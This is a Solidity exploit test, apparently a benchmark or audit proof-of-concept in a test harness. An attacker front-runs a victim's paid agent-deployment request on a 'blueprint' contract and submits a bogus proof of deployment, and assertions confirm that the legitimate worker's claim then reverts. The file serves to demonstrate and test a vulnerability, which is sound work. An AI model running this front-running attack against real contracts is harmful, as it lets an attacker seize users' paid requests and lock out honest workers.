// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.0 <0.9.0;

import "./ExhibitHarness.sol";

contract Exploit_213_L09_r3 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xA77A);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createPaidRequest(bytes32 pid) private returns (bytes32 req) {
        mockToken.mint(VICTIM, 100e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);
        vm.prank(VICTIM);
        req = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        bytes32 pidBefore = keccak256("before");
        bytes32 reqBefore = _createPaidRequest(pidBefore);

        vm.startPrank(WORKER);
        bool okBefore = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidBefore, reqBefore)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker claim before attack failed");

        bytes32 pidVictim = keccak256("victim");
        bytes32 reqVictim = _createPaidRequest(pidVictim);

        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(pidVictim, reqVictim);
        blueprint.submitProofOfDeployment(pidVictim, reqVictim, "bogus");
        vm.stopPrank();

        vm.startPrank(WORKER);
        bool okAfter = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidVictim, reqVictim)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker claim after attack should revert");
    }
}
